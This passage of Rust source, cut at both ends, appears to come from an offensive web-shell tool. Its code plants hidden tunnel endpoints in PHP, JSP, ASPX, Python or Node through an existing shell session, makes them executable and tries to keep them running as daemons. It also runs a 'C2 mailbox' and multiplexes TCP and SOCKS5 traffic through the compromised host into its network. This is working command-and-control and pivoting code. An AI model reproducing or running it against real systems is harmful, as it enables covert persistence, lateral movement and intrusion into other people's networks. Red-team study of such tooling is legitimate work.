                        pairs.append_pair(key, value);
                    }
                }
                url.to_string()
            }
            Err(_) => format!("{}?op={op}", self.endpoint_url),
        }
    }

    fn read_json(response: Response, op: &str) -> Result<Value, String> {
        let status = response.status();
        let text = response
            .text()
            .map_err(|error| format!("读取载体响应失败：{error}"))?;
        if !status.is_success() {
            if status.as_u16() == 403 {
                return Err(format!("隧道载体鉴权失败（{op}: HTTP 403）"));
            }
            return Err(format!(
                "隧道载体返回 HTTP {}（{op}）：{text}",
                status.as_u16()
            ));
        }
        let value: Value = serde_json::from_str(&text)
            .map_err(|error| format!("载体响应不是合法 JSON（{op}）：{error}"))?;
        if value.get("ok") != Some(&Value::Bool(true)) {
            let message = value
                .get("error")
                .and_then(Value::as_str)
                .unwrap_or("ok != true");
            return Err(format!("载体操作失败（{op}）：{message}"));
        }
        Ok(value)
    }

    /// 轻量探活 + 鉴权检查。
    pub fn ping(&self) -> Result<Value, String> {
        self.metrics.begin();
        let started = Instant::now();
        if let Err(error) = self.ensure_not_instance_lost() {
            self.metrics.fail();
            return Err(error);
        }
        let response = match self
            .affinity_get("ping", &[])
            .timeout(Duration::from_secs(10))
            .send()
        {
            Ok(response) => response,
            Err(error) => {
                self.metrics.fail();
                return Err(format!("隧道载体不可达：{error}"));
            }
        };
        if let Err(error) = self.capture_response_affinity(&response) {
            self.metrics.fail();
            return Err(error);
        }
        let result = Self::read_json(response, "ping");
        match &result {
            Ok(_) => self.metrics.ok(started.elapsed().as_millis() as u64),
            Err(_) => self.metrics.fail(),
        }
        result
    }

    /// 在目标侧（PHP 端点所在主机）解析域名，返回去重后的 IP 列表。
    /// 供本地 SOCKS5 入口做「解析后 IP 策略复检 + 固定 IP 连接」。
    pub fn resolve_host(&self, host: &str) -> Result<Vec<std::net::IpAddr>, String> {
        self.run_with_auto_rebind(None, |client| {
            client.ensure_not_instance_lost()?;
            let response = client
                .affinity_get("resolve", &[("host", host.to_string())])
                .timeout(Duration::from_secs(10))
                .send()
                .map_err(|error| format!("目标侧域名解析请求失败：{error}"))?;
            client.capture_response_affinity(&response)?;
            let value = Self::read_json(response, "resolve")?;
            let mut ips = Vec::new();
            if let Some(items) = value.get("ips").and_then(Value::as_array) {
                for item in items {
                    if let Some(text) = item.as_str()
                        && let Ok(ip) = text.parse::<std::net::IpAddr>()
                        && !ips.contains(&ip)
                    {
                        ips.push(ip);
                    }
                }
            }
            Ok(ips)
        })
    }

    /// C2 邮箱：向目标侧有界环形队列投递一条不透明消息，返回单调递增消息 id。
    /// 遵循客户端默认自动重绑策略；单次覆盖请用 `c2_mailbox_put_with_policy`。
    pub fn c2_mailbox_put(&self, payload: &[u8]) -> Result<u64, String> {
        self.c2_mailbox_put_with_policy(payload, None)
    }

    /// C2 邮箱投递（可覆盖自动重绑策略：`Some(true)` 强制重试一次，`Some(false)` 强制关闭）。
    pub fn c2_mailbox_put_with_policy(
        &self,
        payload: &[u8],
        auto_rebind: Option<bool>,
    ) -> Result<u64, String> {
        self.run_with_auto_rebind(auto_rebind, |client| {
            client.ensure_not_instance_lost()?;
            if payload.is_empty() {
                return Err("C2 邮箱消息不能为空".to_string());
            }
            if payload.len() > super::c2::MAX_C2_MESSAGE_BYTES {
                return Err(format!(
                    "C2 邮箱单条消息过大（{} > {} 字节）",
                    payload.len(),
                    super::c2::MAX_C2_MESSAGE_BYTES
                ));
            }
            let builder = client
                .client
                .post(client.op_url("c2_put", &[]))
                .header(TUNNEL_TOKEN_HEADER, &client.token)
                .header("Content-Type", "application/octet-stream")
                .timeout(Duration::from_secs(10))
                .body(payload.to_vec());
            let response = client
                .apply_affinity(builder)
                .send()
                .map_err(|error| format!("C2 邮箱投递失败：{error}"))?;
            client.capture_response_affinity(&response)?;
            let value = Self::read_json(response, "c2_put")?;
            value
                .get("id")
                .and_then(Value::as_u64)
                .ok_or_else(|| "载体 c2_put 响应缺少 id".to_string())
        })
    }

    /// C2 邮箱：拉取 `id > after_id` 的最多 `limit` 条消息（不自动确认；调用方推进游标）。
    /// 遵循客户端默认自动重绑策略；单次覆盖请用 `c2_mailbox_get_with_policy`。
    pub fn c2_mailbox_get(
        &self,
        after_id: u64,
        limit: u32,
    ) -> Result<super::c2::C2MailboxBatch, String> {
        self.c2_mailbox_get_with_policy(after_id, limit, None)
    }

    /// C2 邮箱拉取（可覆盖自动重绑策略）。
    pub fn c2_mailbox_get_with_policy(
        &self,
        after_id: u64,
        limit: u32,
        auto_rebind: Option<bool>,
    ) -> Result<super::c2::C2MailboxBatch, String> {
        self.run_with_auto_rebind(auto_rebind, |client| {
            client.ensure_not_instance_lost()?;
            let limit = limit.clamp(1, super::c2::MAX_C2_MAILBOX_MESSAGES as u32);
            let response = client
                .affinity_get(
                    "c2_get",
                    &[
                        ("after", after_id.to_string()),
                        ("limit", limit.to_string()),
                    ],
                )
                .timeout(Duration::from_secs(10))
                .send()
                .map_err(|error| format!("C2 邮箱拉取失败：{error}"))?;
            client.capture_response_affinity(&response)?;
            let value = Self::read_json(response, "c2_get")?;
            let mut messages = Vec::new();
            let mut next_id = after_id;
            if let Some(items) = value.get("messages").and_then(Value::as_array) {
                for item in items {
                    let Some(id) = item.get("id").and_then(Value::as_u64) else {
                        continue;
                    };
                    let Some(encoded) = item.get("data").and_then(Value::as_str) else {
                        continue;
                    };
                    let data = base64::engine::general_purpose::STANDARD
                        .decode(encoded)
                        .map_err(|error| format!("C2 邮箱消息 Base64 解码失败：{error}"))?;
                    if data.len() > super::c2::MAX_C2_MESSAGE_BYTES {
                        return Err("C2 邮箱返回了超限消息".to_string());
                    }
                    next_id = next_id.max(id);
                    messages.push(super::c2::C2MailboxMessage { id, data });
                }
            }
            messages.sort_by_key(|message| message.id);
            Ok(super::c2::C2MailboxBatch { messages, next_id })
        })
    }

    /// C2 邮箱：清空消息（保留单调递增 id 计数）。
    /// 遵循客户端默认自动重绑策略；单次覆盖请用 `c2_mailbox_clear_with_policy`。
    pub fn c2_mailbox_clear(&self) -> Result<(), String> {
        self.c2_mailbox_clear_with_policy(None)
    }

    /// C2 邮箱清空（可覆盖自动重绑策略）。
    pub fn c2_mailbox_clear_with_policy(&self, auto_rebind: Option<bool>) -> Result<(), String> {
        self.run_with_auto_rebind(auto_rebind, |client| {
            client.ensure_not_instance_lost()?;
            let response = client
                .affinity_get("c2_clear", &[])
                .timeout(Duration::from_secs(10))
                .send()
                .map_err(|error| format!("C2 邮箱清空失败：{error}"))?;
            client.capture_response_affinity(&response)?;
            let _ = Self::read_json(response, "c2_clear")?;
            Ok(())
        })
    }

    /// 探测下行能否边写边 flush：端点间隔 150ms 输出两行标记，按客户端观察到的
    /// 两次到达时间差判断；若一次收到则说明反代缓冲了响应。
    pub fn probe_stream(&self) -> bool {
        if self.ensure_not_instance_lost().is_err() {
            return false;
        }
        let Ok(response) = self
            .affinity_get("probe_stream", &[])
            .timeout(Duration::from_secs(10))
            .send()
        else {
            return false;
        };
        if self.capture_response_affinity(&response).is_err() {
            return false;
        }
        if !response.status().is_success() {
            return false;
        }
        let start = Instant::now();
        let mut response = response;
        let mut text = Vec::new();
        let mut buf = [0u8; 64];
        let mut first_seen: Option<Duration> = None;
        let mut second_seen: Option<Duration> = None;
        loop {
            match response.read(&mut buf) {
                Ok(0) => break,
                Ok(count) => {
                    text.extend_from_slice(&buf[..count]);
                    if first_seen.is_none() && contains_bytes(&text, b"DSW_PROBE:0\n") {
                        first_seen = Some(start.elapsed());
                    }
                    if second_seen.is_none() && contains_bytes(&text, b"DSW_PROBE:1\n") {
                        second_seen = Some(start.elapsed());
                    }
                }
                Err(_) => return false,
            }
        }
        match (first_seen, second_seen) {
            (Some(first), Some(second)) => {
                second.saturating_sub(first) >= Duration::from_millis(80)
            }
            _ => false,
        }
    }

    /// 完整能力探测（心跳/空闲上限取保守值），交给 `select_carrier` 决策。
    pub fn probe(&self) -> Result<CarrierProbe, String> {
        let ping = self.ping()?;
        let stream_ok = self.probe_stream();
        // 端点若在 ping 中声明支持 WebSocket，则实际发起一次 Upgrade 握手验证
        // （同时验证反代是否透传 Upgrade，不仅信任端点声明）。
        let upgrade_supported = self.ws_config.allowed
            && ping.get("websocket") == Some(&Value::Bool(true))
            && match super::ws::WsSession::connect(
                &self.endpoint_url,
                &self.token,
                &self.ws_config,
                &self.affinity,
            ) {
                Ok(session) => {
                    session.close();
                    true
                }
                Err(_) => false,
            };
        // 端点若声明支持 HTTP 分块双向流（Node 独立服务），且 WebSocket 不可用，
        // 则实际发起一次 `?op=duplex` 握手验证请求体流式发送与 chunked 响应是否可用。
        let http_duplex_supported = self.ws_config.allowed
            && !upgrade_supported
            && ping.get("http_duplex") == Some(&Value::Bool(true))
            && match super::http_stream::HttpDuplexSession::connect(
                &self.endpoint_url,
                &self.token,
                &self.ws_config,
                &self.affinity,
            ) {
                Ok(session) => {
                    session.close();
                    true
                }
                Err(_) => false,
            };
        self.ensure_not_instance_lost()?;
        Ok(CarrierProbe {
            upgrade_supported,
            chunked_response_flush: http_duplex_supported && stream_ok,
            request_streaming: http_duplex_supported,
            buffering_detected: !stream_ok,
            max_idle_secs: Some(30),
            max_request_bytes: Some(MAX_PUSH_BYTES as u64),
        })
    }

    /// 上行：把一组帧编码为原始字节追加到服务端队列。
    pub fn push_frames(&self, frames: &[Frame]) -> Result<usize, String> {
        if frames.is_empty() {
            return Ok(0);
        }
        let mut body = Vec::new();
        for frame in frames {
            body.extend_from_slice(&frame.encode()?);
        }
        if body.len() > MAX_PUSH_BYTES {
            return Err(format!(
                "单次 push 超过上限（{} > {MAX_PUSH_BYTES}）",
                body.len()
            ));
        }
        self.ensure_not_instance_lost()?;
        self.metrics.begin();
        let started = Instant::now();
        if let Some(session) = self.ws_session() {
            match session.send_binary(&body) {
                Ok(()) => {
                    self.metrics.ok(started.elapsed().as_millis() as u64);
                    return Ok(body.len());
                }
                Err(error) => {
                    self.metrics.fail();
                    return Err(error);
                }
            }
        }
        if let Some(session) = self.http_duplex_session() {
            match session.send_frames(&body) {
                Ok(()) => {
                    self.metrics.ok(started.elapsed().as_millis() as u64);
                    return Ok(body.len());
                }
                Err(error) => {
                    self.metrics.fail();
                    return Err(error);
                }
            }
        }
        let builder = self
            .client
            .post(self.op_url("push", &[]))
            .header(TUNNEL_TOKEN_HEADER, &self.token)
            .header("Content-Type", "application/octet-stream")
            .timeout(Duration::from_secs(10))
            .body(body.clone());
        let response = match self.apply_affinity(builder).send() {
            Ok(response) => response,
            Err(error) => {
                self.metrics.fail();
                return Err(format!("隧道载体上行失败：{error}"));
            }
        };
        if let Err(error) = self.capture_response_affinity(&response) {
            self.metrics.fail();
            return Err(error);
        }
        let queued = match Self::read_json(response, "push") {
            Ok(value) => value.get("bytes").and_then(Value::as_u64).unwrap_or(0),
            Err(error) => {
                self.metrics.fail();
                return Err(error);
            }
        };
        if queued as usize != body.len() {
            self.metrics.fail();
            return Err(format!(
                "隧道载体上行写入不完整（{} / {} 字节）",
                queued,
                body.len()
            ));
        }
        self.metrics.ok(started.elapsed().as_millis() as u64);
        Ok(queued as usize)
    }

    /// 下行：流式读取服务端返回的帧，直到端点关闭 pull、回调返回 false 或超时。
    ///
    /// 常驻模式下携带并推进 outbox 游标：只有回调返回 `true`（帧已被处理）才把游标
    /// 前移该帧的编码长度；下一次 `pull` 从游标处续读，未确认字节由服务端保留重发。
    /// 网络中断/EOF 视为窗口结束（返回 `Ok`）以便调用方用同一游标重连；仅协议畸形
    /// （`InvalidData`）才返回错误。
    pub fn pull_stream(
        &self,
        max_ms: u64,
        mut on_frame: impl FnMut(Frame) -> bool,
    ) -> Result<(), String> {
        self.ensure_not_instance_lost()?;
        if let Some(session) = self.http_duplex_session() {
            self.pull_stop.store(false, Ordering::SeqCst);
            session.begin_pull();
            let deadline =
                Instant::now() + Duration::from_millis(max_ms.clamp(200, MAX_PULL_WINDOW_MS));
            loop {
                if self.pull_stop.load(Ordering::SeqCst) {
                    return Ok(());
                }
                let remaining = deadline.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    return Ok(());
                }
                let step_ms = (remaining.as_millis() as u64).clamp(1, 200);
                if session.recv_frames(step_ms, &mut on_frame)? {
                    return Ok(());
                }
            }
        }
        if let Some(session) = self.ws_session() {
            self.pull_stop.store(false, Ordering::SeqCst);
            session.begin_pull();
            let deadline =
                Instant::now() + Duration::from_millis(max_ms.clamp(200, MAX_PULL_WINDOW_MS));
            let interval = self.rollover_interval_ms();
            loop {
                if self.pull_stop.load(Ordering::SeqCst) {
                    return Ok(());
                }
                let remaining = deadline.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    return Ok(());
                }
                if interval > 0
                    && session.age() >= Duration::from_millis(interval)
                    && !session.is_closed()
                {
                    match session.rollover(
                        &self.endpoint_url,
                        &self.token,
                        &self.ws_config,
                        &self.affinity,
                    ) {
                        Ok(()) => self.metrics.ws_rollover(),
                        Err(error) => {
                            self.metrics.fail();
                            if super::lb::is_instance_lost_error(&error) {
                                return Err(error);
                            }
                            if let Some(lost) = self.affinity.instance_lost() {
                                return Err(lost.as_error());
                            }
                        }
                    }
                }
                let step_ms = (remaining.as_millis() as u64).clamp(1, 200);
                if session.recv_frames(step_ms, &mut on_frame)? {
                    return Ok(());
                }
            }
        }
        if self.is_short_poll() {
            self.pull_stop.store(false, Ordering::SeqCst);
            let deadline =
                Instant::now() + Duration::from_millis(max_ms.clamp(200, MAX_PULL_WINDOW_MS));
            loop {
                if self.pull_stop.load(Ordering::SeqCst) {
                    return Ok(());
                }
                let remaining = deadline.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    return Ok(());
                }
                let window_ms = (remaining.as_millis() as u64).clamp(200, SHORT_POLL_WINDOW_MS);
                let stopped = self.pull_http_once(window_ms, false, &mut on_frame)?;
                if stopped || self.pull_stop.load(Ordering::SeqCst) {
                    return Ok(());
                }
            }
        }
        let max_ms = max_ms.clamp(200, MAX_PULL_WINDOW_MS);
        let rollover_ms = self.rollover_interval_ms();
        if self.is_persistent() && rollover_ms > 0 && rollover_ms < max_ms {
            // 主动 Connection Rollover：在代理最大存活时间之前按 rollover_ms 切分
            // 底层 pull HTTP 连接，daemon 游标与流状态保持，逻辑流不断开。
            self.pull_stop.store(false, Ordering::SeqCst);
            let deadline = Instant::now() + Duration::from_millis(max_ms);
            loop {
                if self.pull_stop.load(Ordering::SeqCst) {
                    return Ok(());
                }
                let remaining = deadline.saturating_duration_since(Instant::now());
                if remaining.is_zero() {
                    return Ok(());
                }
                let window_ms = (remaining.as_millis() as u64).min(rollover_ms);
                let stopped = self.pull_http_once(window_ms, true, &mut on_frame)?;
                if stopped || self.pull_stop.load(Ordering::SeqCst) {
                    return Ok(());
                }
            }
        }
        let _ = self.pull_http_once(max_ms, false, &mut on_frame)?;
        Ok(())
    }

    /// 执行一次 HTTP `pull` 拉取；返回 `true` 表示回调要求停止。
    fn pull_http_once(
        &self,
        max_ms: u64,
        close_connection: bool,
        on_frame: &mut impl FnMut(Frame) -> bool,
    ) -> Result<bool, String> {
        self.metrics.begin();
        if let Err(error) = self.ensure_not_instance_lost() {
            self.metrics.fail();
            return Err(error);
        }
        self.metrics.begin_pull_window(self.is_persistent());
        let started = Instant::now();
        let mut cursor = self.cursor.load(Ordering::SeqCst);
        let mut request = self
            .affinity_get(
                "pull",
                &[
                    ("max_ms", max_ms.to_string()),
                    ("cursor", cursor.to_string()),
                ],
            )
            .timeout(Duration::from_millis(max_ms + 10_000));
        if close_connection {
            // 主动 Rollover 的每个 pull 窗口都要求独立 TCP/TLS 连接，禁止连接池复用。
            request = request.header(reqwest::header::CONNECTION, "close");
        }
        let response = match request.send() {
            Ok(response) => response,
            Err(error) => {
                self.metrics.fail();
                return Err(format!("隧道载体下行失败：{error}"));
            }
        };
        if let Err(error) = self.capture_response_affinity(&response) {
            self.metrics.fail();
            return Err(error);
        }
        let status = response.status();
        if !status.is_success() {
            let code = status.as_u16();
            let body = response.text().unwrap_or_default();
            if (code == 503 && body.contains("DAEMON_UNAVAILABLE"))
                || (code == 409 && body.contains("DAEMON_CURSOR_ERR"))
            {
                let (marker, current) = if code == 503 {
                    ("daemon:unavailable", "DAEMON_UNAVAILABLE")
                } else {
                    ("daemon:cursor_mismatch", "DAEMON_CURSOR_ERR")
                };
                self.affinity
                    .report_instance_lost(marker, "running", current);
                self.metrics.fail();
                return Err(self
                    .affinity
                    .instance_lost()
                    .map(|lost| lost.as_error())
                    .unwrap_or_else(|| format!("{}: {current}", super::lb::INSTANCE_LOST_CODE)));
            }
            self.metrics.fail();
            if code == 403 {
                return Err("隧道载体鉴权失败（pull: HTTP 403）".to_string());
            }
            return Err(format!("隧道载体返回 HTTP {code}（pull）：{body}"));
        }
        let mut reader = response;
        loop {
            match read_frame(&mut reader) {
                Ok(Some(frame)) => {
                    let frame_len = (FRAME_HEADER_LEN + frame.payload.len()) as u64;
                    if !on_frame(frame) {
                        self.metrics.ok(started.elapsed().as_millis() as u64);
                        return Ok(true);
                    }
                    cursor = cursor.saturating_add(frame_len);
                    self.cursor.store(cursor, Ordering::SeqCst);
                }
                Ok(None) => {
                    self.metrics.ok(started.elapsed().as_millis() as u64);
                    return Ok(false);
                }
                Err(error) => {
                    if error.kind() == io::ErrorKind::InvalidData {
                        self.metrics.fail();
                        return Err(format!("隧道载体下行帧解析失败：{error}"));
                    }
                    // 连接被代理/窗口终止：当前帧未完成则游标未前移，下次重连重发。
                    self.metrics.ok(started.elapsed().as_millis() as u64);
                    return Ok(false);
                }
            }
        }
    }

    /// 通知服务端 pull 循环退出（用于客户端提前结束）。
    pub fn stop_pull(&self) {
        self.pull_stop.store(true, Ordering::SeqCst);
        if let Some(session) = self.ws_session() {
            session.request_stop_pull();
            return;
        }
        if let Some(session) = self.http_duplex_session() {
            session.request_stop_pull();
            return;
        }
        if let Ok(response) = self
            .affinity_get("stop", &[])
            .timeout(Duration::from_secs(2))
            .send()
        {
            let _ = self.capture_response_affinity(&response);
        }
    }

    /// 清理服务端临时队列状态（关闭隧道时调用）。
    pub fn destroy(&self) {
        if let Some(session) = self.ws_session() {
            session.close();
        }
        if let Some(session) = self.take_http_duplex_session() {
            session.close();
        }
        if let Ok(response) = self
            .affinity_get("destroy", &[])
            .timeout(Duration::from_secs(2))
            .send()
        {
            let _ = self.capture_response_affinity(&response);
        }
    }

    /// 单次请求-响应事务的自动重绑版本：强制开启一次自动重绑（即使通道默认策略关闭）。
    /// 该操作可能对非幂等目标重复投递输入，仅应在调用方显式 opt-in 时使用。
    pub fn transact_with_auto_rebind(
        &self,
        target: &str,
        input: &[u8],
        max_ms: u64,
    ) -> Result<Vec<u8>, String> {
        self.transact_with_auto_rebind_mode(target, input, max_ms, Some(true))
    }

    /// 单次事务（可覆盖自动重绑策略）：`None` 遵循通道默认策略，`Some(true)` 强制开启，
    /// `Some(false)` 强制关闭。
    pub fn transact_with_auto_rebind_mode(
        &self,
        target: &str,
        input: &[u8],
        max_ms: u64,
        auto_rebind: Option<bool>,
    ) -> Result<Vec<u8>, String> {
        self.run_with_auto_rebind(auto_rebind, |client| {
            client.transact_once(target, input, max_ms)
        })
    }

    /// 在已建立的载体上完成一次请求-响应交换（遵循通道级默认自动重绑策略）：
    /// `OPEN(host:port)` → `OPEN_OK` → 发送 `input` + `HALF_CLOSE` → 读取目标响应直到
    /// 目标 `HALF_CLOSE` / 连接关闭。返回目标写回的全部字节。
    ///
    /// 这一路径把真实 `MuxEngine`（客户端）接到 PHP 端多路复用器上，可作为后续
    /// 本地 SOCKS5 入口的单流转发内核。
    pub fn transact(&self, target: &str, input: &[u8], max_ms: u64) -> Result<Vec<u8>, String> {
        self.transact_with_auto_rebind_mode(target, input, max_ms, None)
    }

    fn transact_once(&self, target: &str, input: &[u8], max_ms: u64) -> Result<Vec<u8>, String> {
        let max_ms = max_ms.clamp(300, MAX_PULL_WINDOW_MS);
        let mut engine = MuxEngine::new(
            super::wire_id(&self.token),
            Role::Client,
            MuxConfig::default(),
        );
        let stream_id = engine
            .open_stream_to(target)
            .map_err(|error| error.to_string())?;
        self.push_frames(&engine.take_outbound())?;

        let (tx, rx) = mpsc::channel::<Result<Frame, String>>();
        let pull_client = self.clone();
        let mut output = Vec::new();
        let mut offset = 0usize;
        let mut fin_sent = false;
        let mut failed: Option<String> = None;
        let started = Instant::now();
        let hard_deadline = Duration::from_millis(max_ms + 3_000);

        thread::scope(|scope| {
            scope.spawn(move || {
                let result = pull_client.pull_stream(max_ms, |frame| tx.send(Ok(frame)).is_ok());
                if let Err(error) = result {
                    let _ = tx.send(Err(error));
                }
            });
            loop {
                let elapsed = started.elapsed();
                if elapsed >= hard_deadline {
                    failed = Some("隧道转发超时".to_string());
                    break;
                }
                let wait = (hard_deadline - elapsed).min(Duration::from_millis(150));
                let incoming = match rx.recv_timeout(wait) {
                    Ok(item) => item,
                    Err(mpsc::RecvTimeoutError::Timeout) => continue,
                    Err(mpsc::RecvTimeoutError::Disconnected) => {
                        if failed.is_none() {
                            failed = Some("隧道载体下行提前结束".to_string());
                        }
                        break;
                    }
                };
                match incoming {
                    Err(error) => {
                        failed = Some(error);
                        break;
                    }
                    Ok(frame) => {
                        let events = match engine.ingest(frame) {
                            Ok(events) => events,
                            Err(error) => {
                                failed = Some(error.to_string());
                                break;
                            }
                        };
                        let mut remote_fin = false;
                        for event in events {
                            match event {
                                MuxEvent::Data { bytes, .. } => output.extend_from_slice(&bytes),
                                MuxEvent::RemoteFin { .. } => remote_fin = true,
                                MuxEvent::Reset { .. } => {
                                    failed = Some("目标连接被重置或拒绝".to_string());
                                }
                                _ => {}
                            }
                        }
                        if failed.is_some() {
                            break;
                        }
                        if !fin_sent {
                            while offset < input.len() {
                                match engine.send_data(stream_id, &input[offset..]) {
                                    Ok(SendOutcome::Sent(0)) | Ok(SendOutcome::Blocked) => break,
                                    Ok(SendOutcome::Sent(count)) => offset += count,
                                    Err(error) => {
                                        failed = Some(error.to_string());
                                        break;
                                    }
                                }
                            }
                            if failed.is_some() {
                                break;
                            }
                            if offset >= input.len() {
                                if let Err(error) = engine.close_stream(stream_id) {
                                    failed = Some(error.to_string());
                                    break;
                                }
                                fin_sent = true;
                            }
                        }
                        let outbound = engine.take_outbound();
                        if !outbound.is_empty()
                            && let Err(error) = self.push_frames(&outbound)
                        {
                            failed = Some(error);
                            break;
                        }
                        if remote_fin {
                            break;
                        }
                    }
                }
            }
            self.stop_pull();
        });

        if let Some(error) = failed {
            return Err(error);
        }
        Ok(output)
    }
}

fn contains_bytes(haystack: &[u8], needle: &[u8]) -> bool {
    !needle.is_empty()
        && haystack
            .windows(needle.len())
            .any(|window| window == needle)
}

/// 已部署的 PHP 隧道载体（绑定到某条 `TunnelSession`）。
pub struct DeployedCarrier {
    pub runtime: TunnelRuntime,
    pub client: PhpCarrierClient,
    pub remote_path: String,
    pub endpoint_url: String,
    pub token: String,
    pub session_id: Option<String>,
    pub probe: CarrierProbe,
    pub decision: CarrierDecision,
    /// 是否成功拉起常驻 PHP 端点（daemon 模式：目标 socket 跨 pull 窗口保留）。
    pub persistent: bool,
}

/// 把 PHP 隧道端点上传到目标目录并完成连通性与载体能力探测（兼容旧入口）。
pub fn deploy_php_carrier(
    protocol: &dyn Protocol,
    session: &dyn SessionState,
    settings: &AppSettings,
    shell_endpoint: &str,
    remote_dir: Option<&str>,
    current_dir: Option<&str>,
    session_id: Option<&str>,
) -> Result<DeployedCarrier, String> {
    deploy_runtime_carrier(
        TunnelRuntime::Php,
        protocol,
        session,
        settings,
        shell_endpoint,
        remote_dir,
        current_dir,
        session_id,
    )
}

/// 按 Shell 会话的协议/端点后缀选择运行时并部署对应隧道端点。
pub fn deploy_tunnel_carrier(
    protocol: &dyn Protocol,
    session: &dyn SessionState,
    settings: &AppSettings,
    shell_endpoint: &str,
    remote_dir: Option<&str>,
    current_dir: Option<&str>,
    session_id: Option<&str>,
) -> Result<DeployedCarrier, String> {
    if protocol.id() == "builtin.asp.v1" {
        return Err(
            "经典 ASP 隧道端点暂不支持（当前支持 PHP / JSP / ASPX / Python / Node）".to_string(),
        );
    }
    let runtime = TunnelRuntime::from_protocol_id(protocol.id())
        .or_else(|| TunnelRuntime::from_endpoint(shell_endpoint))
        .unwrap_or(TunnelRuntime::Php);
    deploy_runtime_carrier(
        runtime,
        protocol,
        session,
        settings,
        shell_endpoint,
        remote_dir,
        current_dir,
        session_id,
    )
}

/// 把指定运行时的隧道端点上传到目标目录并完成连通性与载体能力探测。
///
/// `shell_endpoint` 用于派生同目录端点 URL；`remote_dir` 优先于 `current_dir`。
/// 探测失败会尽力删除已上传文件，避免在目标留下无用端点。
#[allow(clippy::too_many_arguments)] // 部署参数固定（协议/会话/设置/端点/目录/会话 id）
pub fn deploy_runtime_carrier(
    runtime: TunnelRuntime,
    protocol: &dyn Protocol,
    session: &dyn SessionState,
    settings: &AppSettings,
    shell_endpoint: &str,
    remote_dir: Option<&str>,
    current_dir: Option<&str>,
    session_id: Option<&str>,
) -> Result<DeployedCarrier, String> {
    let token = format!(
        "{}{}",
        uuid::Uuid::new_v4().simple(),
        uuid::Uuid::new_v4().simple()
    );
    let token_hash = crate::policy::sha256_hex(&token);
    let payload = match runtime {
        TunnelRuntime::Php => build_php_payload(&token),
        other => super::endpoints::build_payload(other, &token_hash)
            .ok_or_else(|| format!("{} 隧道端点尚未支持", other.label()))?,
    };
    let filename = format!(".dsw_t_{}.{}", &token[..12], runtime.extension());
    let dir = remote_dir
        .map(str::trim)
        .filter(|value| !value.is_empty())
        .or_else(|| current_dir.map(str::trim).filter(|value| !value.is_empty()))
        .ok_or_else(|| "无法确定远端载体部署目录：请显式提供 remoteDir".to_string())?;
    let clean_dir = if dir == "/" {
        String::new()
    } else {
        dir.trim_end_matches(['/', '\\']).to_string()
    };
    let remote_path = format!("{clean_dir}/{filename}");
    let endpoint_url = derive_endpoint_url(shell_endpoint, &filename)?;
    protocol
        .write_file(session, &remote_path, payload.as_bytes(), settings)
        .map_err(|error| format!("上传隧道载体失败（{remote_path}）：{error}"))?;
    // CGI/脚本型运行时可能需要可执行位（如 Python / Node CGI）；尽力设置，失败不阻塞。
    if matches!(runtime, TunnelRuntime::Python | TunnelRuntime::Node) {
        let quoted = remote_path.replace('\'', "'\\''");
        let _ = protocol.execute_command(session, &format!("chmod 755 '{quoted}'"), settings);
    }

    let client = PhpCarrierClient::new(endpoint_url.clone(), token.clone(), settings);
    if let Err(error) = client.ping() {
        let _ = protocol.delete_path(session, &remote_path, settings);
        return Err(format!("隧道载体上传成功但探测失败：{error}"));
    }
    let mut probe = match client.probe() {
        Ok(probe) => probe,
        Err(error) => {
            let _ = protocol.delete_path(session, &remote_path, settings);
            client.destroy();
            return Err(format!("隧道载体能力探测失败：{error}"));
        }
    };
    let mut decision = crate::tunnel::carrier::select_carrier(&probe);
    if decision.mode == CarrierMode::FullDuplex
        && let Err(_error) = client.enable_full_duplex()
    {
        // Upgrade 握手失败（例如反代拦截）：去掉全双工能力后按原优先级降级。
        probe.upgrade_supported = false;
        decision = super::carrier::select_carrier(&probe);
    }
    if decision.mode == CarrierMode::HalfDuplexChunked
        && client.enable_half_duplex_chunked().is_err()
    {
        probe.request_streaming = false;
        probe.chunked_response_flush = false;
        decision = super::carrier::select_carrier(&probe);
    }
    let mut persistent = false;
    if decision.mode == CarrierMode::ShortPoll {
        // ShortPoll 依赖常驻端点跨短轮询请求保持目标流状态；目前 PHP / Python / Node
        // daemon 与 JSP JVM 静态状态提供。
        if matches!(
            runtime,
            TunnelRuntime::Php | TunnelRuntime::Jsp | TunnelRuntime::Python | TunnelRuntime::Node
        ) {
            let _ = client.ensure_persistent();
            persistent = client.is_persistent();
        }
        if !persistent {
            let _ = protocol.delete_path(session, &remote_path, settings);
            client.destroy();
            return Err(format!(
                "目标链路缓冲了流式响应，且 {} 端点无法启用常驻模式，不能建立 ShortPoll 隧道载体（请关闭反代缓冲或改用其它载体）",
                runtime.label()
            ));
        }
        client.set_short_poll(true);
    } else if !matches!(
        decision.mode,
        CarrierMode::FullDuplex | CarrierMode::HalfDuplexChunked
    ) && matches!(
        runtime,
        TunnelRuntime::Php | TunnelRuntime::Jsp | TunnelRuntime::Python | TunnelRuntime::Node
    ) {
        // PHP / Python / Node 常驻 CLI daemon；JSP 使用 JVM 静态状态跨 pull 窗口保留流；
        // ASPX 保持非持久每 pull 窗口模式。
        let _ = client.ensure_persistent();
        persistent = client.is_persistent();
    }
    Ok(DeployedCarrier {
        runtime,
        persistent,
        client,
        remote_path,
        endpoint_url,
        token,
        session_id: session_id.map(str::to_string),
        probe,
        decision,
    })
}

/// 清理已部署载体的远端端点文件（best-effort，短超时）。
pub(crate) fn cleanup_remote_payload(state: &crate::AppState, carrier: &DeployedCarrier) {
    let Some(session_id) = carrier.session_id.as_deref() else {
        return;
    };
    let Ok(ctx) = crate::commands::session_ctx(state, session_id) else {
        return;
    };
    let session = {
        let Ok(mut sessions) = state.sessions.lock() else {
            return;
        };
        sessions
            .get_mut(session_id)
            .ok()
            .map(|session| session.state.clone())
    };
    let Some(session) = session else {
        return;
    };
    let mut settings = ctx.settings.clone();
    settings.default_timeout_secs = settings.default_timeout_secs.clamp(1, 2);
    let _ = ctx
        .protocol
        .delete_path(session.as_ref(), &carrier.remote_path, &settings);
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tunnel::test_util::*;
    use std::io::Write;
    use std::net::TcpStream;

    #[test]
    fn payload_hides_token_and_endpoint_url_derives_sibling_path() {
        let payload = build_php_payload("super-secret-token");
        assert!(payload.starts_with("<?php"));
        assert!(!payload.contains("super-secret-token"));
        assert!(payload.contains("hash('sha256'"));
        assert!(payload.contains("stream_socket_client"));
        let url = derive_endpoint_url(
